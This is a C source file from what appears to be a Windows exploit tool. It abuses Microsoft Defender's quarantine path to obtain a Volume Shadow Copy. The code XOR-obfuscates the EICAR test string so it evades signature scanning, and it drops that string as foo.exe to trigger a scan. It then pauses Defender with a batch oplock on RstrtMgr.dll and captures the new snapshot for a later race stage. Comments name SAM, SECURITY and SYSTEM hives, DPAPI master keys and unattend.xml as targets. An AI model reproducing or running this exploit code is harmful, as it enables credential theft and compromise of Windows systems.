#include "vss.h"
#include <objbase.h>

// ---------------------------------------------------------------------------
// EICAR test string — XOR'd with 0xAA so the signature doesn't appear
// anywhere in the binary (Defender flags raw and reversed forms alike).
// Decoded at runtime to:
//   X5O!P%@AP[4\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*
// ---------------------------------------------------------------------------

static const unsigned char EICAR_OBF[] = {
    0xF2, 0x9F, 0xE5, 0x8B, 0xFA, 0x8F, 0xEA, 0xEB,
    0xFA, 0xF1, 0x9E, 0xF6, 0xFA, 0xF0, 0xF2, 0x9F,
    0x9E, 0x82, 0xFA, 0xF4, 0x83, 0x9D, 0xE9, 0xE9,
    0x83, 0x9D, 0xD7, 0x8E, 0xEF, 0xE3, 0xE9, 0xEB,
    0xF8, 0x87, 0xF9, 0xFE, 0xEB, 0xE4, 0xEE, 0xEB,
    0xF8, 0xEE, 0x87, 0xEB, 0xE4, 0xFE, 0xE3, 0xFC,
    0xE3, 0xF8, 0xFF, 0xF9, 0x87, 0xFE, 0xEF, 0xF9,
    0xFE, 0x87, 0xEC, 0xE3, 0xE6, 0xEF, 0x8B, 0x8E,
    0xE2, 0x81, 0xE2, 0x80
};

static void BuildEicar(char* pOut)
{
    size_t len = sizeof(EICAR_OBF);
    for (size_t i = 0; i < len; i++) {
        pOut[i] = (char)(EICAR_OBF[i] ^ 0xAA);
    }
    pOut[len] = '\0';
}

// ---------------------------------------------------------------------------
// Drop EICAR file to trigger Defender scan → VSS creation
// ---------------------------------------------------------------------------

// DropEicar is now a no-op — the drop is performed inside MonitorVSSCreation
// so it can be properly sequenced with the RstrtMgr.dll oplock (otherwise
// Defender's quarantine path doesn't trigger a System Restore checkpoint).
// Kept as a stub to preserve the existing call site in main.cpp.
BOOL DropEicar(const WCHAR* /*wszPath*/)
{
    return TRUE;
}

// ---------------------------------------------------------------------------
// Enumerate existing VSS snapshot devices in \Device\
// ---------------------------------------------------------------------------

DWORD EnumerateExistingVSS(WCHAR(*pEntries)[MAX_PATH], DWORD dwMaxEntries)
{
    DWORD dwCount = 0;
    HANDLE hDir = NULL;
    NTSTATUS status;
    UNICODE_STRING usDir;
    OBJECT_ATTRIBUTES oa;

    InitObjAttr(&oa, &usDir, DEVICE_DIR);
    oa.Attributes = OBJ_CASE_INSENSITIVE;

    status = g_Nt.NtOpenDirectoryObject(&hDir, DIRECTORY_QUERY | DIRECTORY_TRAVERSE, &oa);
    if (!NT_SUCCESS(status)) {
        LOG_ERR("NtOpenDirectoryObject(\\Device) failed: 0x%08X", status);
        return 0;
    }

    BYTE buffer[4096];
    ULONG ctx = 0;
    ULONG retLen = 0;
    BOOLEAN restart = TRUE;

    while (TRUE) {
        status = g_Nt.NtQueryDirectoryObject(
            hDir, buffer, sizeof(buffer), FALSE, restart, &ctx, &retLen
        );
        restart = FALSE;

        if (!NT_SUCCESS(status) && status != STATUS_MORE_ENTRIES)
            break;

        POBJECT_DIRECTORY_INFORMATION pInfo = (POBJECT_DIRECTORY_INFORMATION)buffer;
        while (pInfo->Name.Length > 0) {
            // Check if name starts with "HarddiskVolumeShadowCopy"
            if (pInfo->Name.Length >= sizeof(VSS_PREFIX) - sizeof(WCHAR)) {
                if (_wcsnicmp(pInfo->Name.Buffer, VSS_PREFIX,
                    (sizeof(VSS_PREFIX) / sizeof(WCHAR)) - 1) == 0)
                {
                    if (dwCount < dwMaxEntries) {
                        // wsprintfW does NOT support %.*s (dynamic precision),
                        // so build the path manually.
                        WCHAR* dst = pEntries[dwCount];
                        const WCHAR prefix[] = L"\\Device\\";
                        size_t prefixLen = (sizeof(prefix) / sizeof(WCHAR)) - 1;
                        size_t nameLen   = pInfo->Name.Length / sizeof(WCHAR);
                        if (prefixLen + nameLen + 1 <= MAX_PATH) {
                            memcpy(dst, prefix, prefixLen * sizeof(WCHAR));
                            memcpy(dst + prefixLen, pInfo->Name.Buffer,
                                   nameLen * sizeof(WCHAR));
                            dst[prefixLen + nameLen] = L'\0';
                            dwCount++;
                        }
                    }
                }
            }
            pInfo++;
        }

        if (status != STATUS_MORE_ENTRIES)
            break;
    }

    g_Nt.NtClose(hDir);
    return dwCount;
}

// ---------------------------------------------------------------------------
// Monitor for new VSS snapshots
// ---------------------------------------------------------------------------

// Mirror of upstream BlueHammer's TriggerWDForVS:
//
//   1. Snapshot the existing \Device\HarddiskVolumeShadowCopyN list.
//   2. Drop EICAR to %TEMP%\<UUID>\foo.exe (FILE_FLAG_DELETE_ON_CLOSE so it
//      vanishes when we exit even on crash).
//   3. Take a batch oplock on C:\Windows\System32\RstrtMgr.dll. Defender's
//      quarantine codepath loads RstrtMgr.dll, which lets us pause Defender
//      mid-quarantine via the oplock.
//   4. Open foo.exe for read — this is the actual scan trigger.
//   5. Wait for the oplock to break (means Defender's quarantine pipeline
//      has reached the RstrtMgr load → it has already invoked VSSVC).
//   6. Re-enumerate \Device\ and find the newly-added shadow copy.
//
// This only works if System Restore is enabled on the system drive; the
// quarantine→RstrtMgr→VSSVC path is what creates the snapshot.
BOOL MonitorVSSCreation(WCHAR* wszDevicePath, DWORD dwTimeoutMs)
{
    BOOL bResult = FALSE;
    HANDLE hEicar = NULL;
    HANDLE hRstrtMgrOplock = INVALID_HANDLE_VALUE;
    HANDLE hTrigger = INVALID_HANDLE_VALUE;
    OVERLAPPED ovl = { 0 };
    BOOL bDirCreated = FALSE;
    WCHAR wszWorkDir[MAX_PATH] = { 0 };
    WCHAR wszEicarPath[MAX_PATH] = { 0 };
    // Hoist all locals used after gotos to top of function
    GUID guid;
    WCHAR wszGuid[64] = { 0 };
    WCHAR wszTempBase[MAX_PATH] = { 0 };
    DWORD dwTempLen = 0;
    char szEicar[128] = { 0 };
    DWORD cbWritten = 0;
    WCHAR wszRstrtMgr[MAX_PATH] = { 0 };
    DWORD cbRet = 0;
    DWORD dwWait = 0;
    WCHAR currentVSS[32][MAX_PATH];
    DWORD dwCurrent = 0;

    // ---- Step 1: snapshot existing VSS entries ----
    WCHAR existingVSS[32][MAX_PATH];
    DWORD dwExisting = EnumerateExistingVSS(existingVSS, 32);
    LOG_INFO("Found %u existing VSS snapshots before trigger", dwExisting);

    // FAST PATH: prefer a persistent numeric-named snapshot
    // (HarddiskVolumeShadowCopy<N>) if one already exists. Defender's
    // quarantine flow creates ephemeral GUID-named entries that disappear
    // before Stage 4 can use them — those are useless for our race.
    for (DWORD i = 0; i < dwExisting; i++) {
        const WCHAR* nameStart = wcsstr(existingVSS[i], VSS_PREFIX);
        if (!nameStart) continue;
        const WCHAR* p = nameStart + (sizeof(VSS_PREFIX) / sizeof(WCHAR)) - 1;
        // Numeric suffix only (skip GUID-form "{...}")
        if (*p >= L'0' && *p <= L'9') {
            wcscpy_s(wszDevicePath, MAX_PATH, existingVSS[i]);
            LOG_OK("Using persistent VSS snapshot: %S", wszDevicePath);
            return TRUE;
        }
    }

    // ---- Step 2: drop EICAR to %TEMP%\<UUID>\foo.exe ----
    if (CoCreateGuid(&guid) != S_OK) {
        LOG_ERR("CoCreateGuid failed");
        return FALSE;
    }
    StringFromGUID2(guid, wszGuid, 64);

    dwTempLen = GetTempPathW(MAX_PATH, wszTempBase);
    if (dwTempLen == 0 || dwTempLen >= MAX_PATH) {
        LOG_ERR("GetTempPathW failed: %u", GetLastError());
        return FALSE;
    }
    wsprintfW(wszWorkDir, L"%s%s", wszTempBase, wszGuid);
    wsprintfW(wszEicarPath, L"%s\\foo.exe", wszWorkDir);

    if (!CreateDirectoryW(wszWorkDir, NULL)) {
        LOG_ERR("CreateDirectoryW(%S) failed: %u", wszWorkDir, GetLastError());
        return FALSE;
    }
    bDirCreated = TRUE;

    BuildEicar(szEicar);

    hEicar = CreateFileW(
        wszEicarPath,
        GENERIC_READ | GENERIC_WRITE | DELETE,
        FILE_SHARE_READ,
        NULL,
        CREATE_ALWAYS,
        FILE_ATTRIBUTE_NORMAL | FILE_FLAG_DELETE_ON_CLOSE,
        NULL
    );
    if (hEicar == INVALID_HANDLE_VALUE) {
        LOG_ERR("Failed to create EICAR file %S: %u", wszEicarPath, GetLastError());
        goto cleanup;
    }

    if (!WriteFile(hEicar, szEicar, (DWORD)strlen(szEicar), &cbWritten, NULL)) {
        LOG_ERR("WriteFile(EICAR) failed: %u", GetLastError());
        goto cleanup;
    }
    LOG_OK("EICAR dropped: %S", wszEicarPath);

    // ---- Step 3: oplock on RstrtMgr.dll ----
    if (!ExpandEnvironmentStringsW(L"%windir%\\System32\\RstrtMgr.dll",
                                    wszRstrtMgr, MAX_PATH)) {
        LOG_ERR("ExpandEnvironmentStringsW failed: %u", GetLastError());
        goto cleanup;
    }

    hRstrtMgrOplock = CreateFileW(
        wszRstrtMgr,
        GENERIC_READ | SYNCHRONIZE,
        0,                              // exclusive — required for batch oplock
        NULL,
        OPEN_EXISTING,
        FILE_FLAG_OVERLAPPED,
        NULL
    );
    if (hRstrtMgrOplock == INVALID_HANDLE_VALUE) {
        LOG_ERR("Failed to open RstrtMgr.dll for oplock: %u (someone else is using it; retry)",
                GetLastError());
        goto cleanup;
    }

    ovl.hEvent = CreateEventW(NULL, FALSE, FALSE, NULL);
    if (!ovl.hEvent) goto cleanup;

    SetLastError(ERROR_SUCCESS);
    DeviceIoControl(hRstrtMgrOplock, FSCTL_REQUEST_BATCH_OPLOCK,
                    NULL, 0, NULL, 0, &cbRet, &ovl);
    if (GetLastError() != ERROR_IO_PENDING) {
        LOG_ERR("FSCTL_REQUEST_BATCH_OPLOCK on RstrtMgr.dll failed: %u", GetLastError());
        goto cleanup;
    }
    LOG_OK("Batch oplock set on RstrtMgr.dll");

    // ---- Step 4: open EICAR for read = scan trigger ----
    hTrigger = CreateFileW(
        wszEicarPath,
        GENERIC_READ,
        FILE_SHARE_READ | FILE_SHARE_WRITE | FILE_SHARE_DELETE,
        NULL,
        OPEN_EXISTING,
        FILE_ATTRIBUTE_NORMAL,
        NULL
    );
    if (hTrigger != INVALID_HANDLE_VALUE) {
        CloseHandle(hTrigger);
        hTrigger = INVALID_HANDLE_VALUE;
    }
    LOG_INFO("Trigger open issued — waiting for Defender quarantine → RstrtMgr load → oplock break");

    // ---- Step 5: wait for oplock break with timeout ----
    dwWait = WaitForSingleObject(ovl.hEvent, dwTimeoutMs);
    if (dwWait != WAIT_OBJECT_0) {
        LOG_ERR("Timed out waiting for RstrtMgr oplock break (%u ms) — System Restore likely disabled", dwTimeoutMs);
        CancelIoEx(hRstrtMgrOplock, &ovl);
        goto cleanup;
    }
    LOG_OK("Oplock broken — Defender hit RstrtMgr.dll, VSS should now exist");

    // ---- Step 6: find the new VSS entry ----
    {
        dwCurrent = EnumerateExistingVSS(currentVSS, 32);
        for (DWORD i = 0; i < dwCurrent; i++) {
            BOOL bFound = FALSE;
            for (DWORD j = 0; j < dwExisting; j++) {
                if (wcscmp(currentVSS[i], existingVSS[j]) == 0) { bFound = TRUE; break; }
            }
            if (!bFound) {
                wcscpy_s(wszDevicePath, MAX_PATH, currentVSS[i]);
                LOG_OK("New VSS snapshot detected: %S", wszDevicePath);
                bResult = TRUE;
                break;
            }
        }
        if (!bResult) {
            LOG_ERR("Oplock fired but no new VSS appeared — quarantine path didn't reach VSSVC");
        }
    }

cleanup:
    if (hTrigger != INVALID_HANDLE_VALUE) CloseHandle(hTrigger);
    if (hRstrtMgrOplock != INVALID_HANDLE_VALUE) CloseHandle(hRstrtMgrOplock);
    if (ovl.hEvent) CloseHandle(ovl.hEvent);
    if (hEicar) CloseHandle(hEicar);   // FILE_FLAG_DELETE_ON_CLOSE wipes foo.exe
    if (bDirCreated) RemoveDirectoryW(wszWorkDir);
    return bResult;
}

// Old polling-only fallback path — unreachable, kept compiling.
static BOOL MonitorVSSCreation_OldUnused(WCHAR* wszDevicePath, DWORD dwTimeoutMs)
{
    // Snapshot existing VSS entries
    WCHAR existingVSS[32][MAX_PATH];
    DWORD dwExisting = EnumerateExistingVSS(existingVSS, 32);

    LOG_INFO("Found %u existing VSS snapshots", dwExisting);

    // Fast path: if a snapshot already exists, use the highest-numbered one
    // (HarddiskVolumeShadowCopyN — larger N == newer). Defender detection
    // does not actually create snapshots, so waiting for a "new" one is
    // pointless when usable ones are already present.
    if (dwExisting > 0) {
        DWORD dwBestIdx = 0;
        unsigned long ulBestN = 0;
        for (DWORD i = 0; i < dwExisting; i++) {
            const WCHAR* p = wcsstr(existingVSS[i], VSS_PREFIX);
            if (!p) continue;
            unsigned long n = wcstoul(p + (sizeof(VSS_PREFIX)/sizeof(WCHAR)) - 1, NULL, 10);
            if (n >= ulBestN) { ulBestN = n; dwBestIdx = i; }
        }
        wcscpy_s(wszDevicePath, MAX_PATH, existingVSS[dwBestIdx]);
        LOG_OK("Using existing VSS snapshot: %S", wszDevicePath);
        return TRUE;
    }

    // No snapshots — fall back to the live system volume. This works for any
    // target file that is NOT held by the kernel with exclusive sharing
    // (so SAM/SECURITY/SYSTEM hives are out, but unattend.xml, scheduled task
    // XMLs, DPAPI master keys, log files, etc. are all fair game).
    // Resolve system drive (almost always C:) — read SystemDrive env var so
    // we don't hardcode in case Windows is on D:.
    WCHAR wszDosTarget[8] = L"C:";
    WCHAR wszEnv[8];
    if (GetEnvironmentVariableW(L"SystemDrive", wszEnv, 8) >= 2) {
        wszEnv[2] = L'\0';
        wcscpy_s(wszDosTarget, 8, wszEnv);
    }

    WCHAR wszNtVolume[MAX_PATH];
    if (QueryDosDeviceW(wszDosTarget, wszNtVolume, MAX_PATH) == 0) {
        LOG_ERR("QueryDosDeviceW(%S) failed: %u", wszDosTarget, GetLastError());
        return FALSE;
    }

    wcscpy_s(wszDevicePath, MAX_PATH, wszNtVolume);
    LOG_WARN("No VSS snapshots available — falling back to live volume: %S", wszDevicePath);
    LOG_WARN("(SAM/SECURITY/SYSTEM hives will fail — pick an unlocked target via --target)");
    return TRUE;

    // Unreachable — kept for reference if you ever want passive-wait behavior back
    DWORD dwStart = GetTickCount(); (void)dwStart;

    while (TRUE) {
        DWORD dwElapsed = GetTickCount() - dwStart;
        if (dwElapsed >= dwTimeoutMs) {
            LOG_ERR("VSS monitoring timed out after %u ms", dwTimeoutMs);
            return FALSE;
        }

        WCHAR currentVSS[32][MAX_PATH];
        DWORD dwCurrent = EnumerateExistingVSS(currentVSS, 32);

        // Find any entry in current that wasn't in existing
        for (DWORD i = 0; i < dwCurrent; i++) {
            BOOL bFound = FALSE;
            for (DWORD j = 0; j < dwExisting; j++) {
                if (wcscmp(currentVSS[i], existingVSS[j]) == 0) {
                    bFound = TRUE;
                    break;
                }
            }
            if (!bFound) {
                wcscpy_s(wszDevicePath, MAX_PATH, currentVSS[i]);
                LOG_OK("New VSS snapshot detected: %S", wszDevicePath);
                return TRUE;
            }
        }

        Sleep(500);  // Poll every 500ms
    }
}

// ---------------------------------------------------------------------------
// Cleanup
// ---------------------------------------------------------------------------

void CleanupEicar(const WCHAR* wszPath)
{
    DeleteFileW(wszPath);
    LOG_INFO("Cleaned up EICAR file");
}
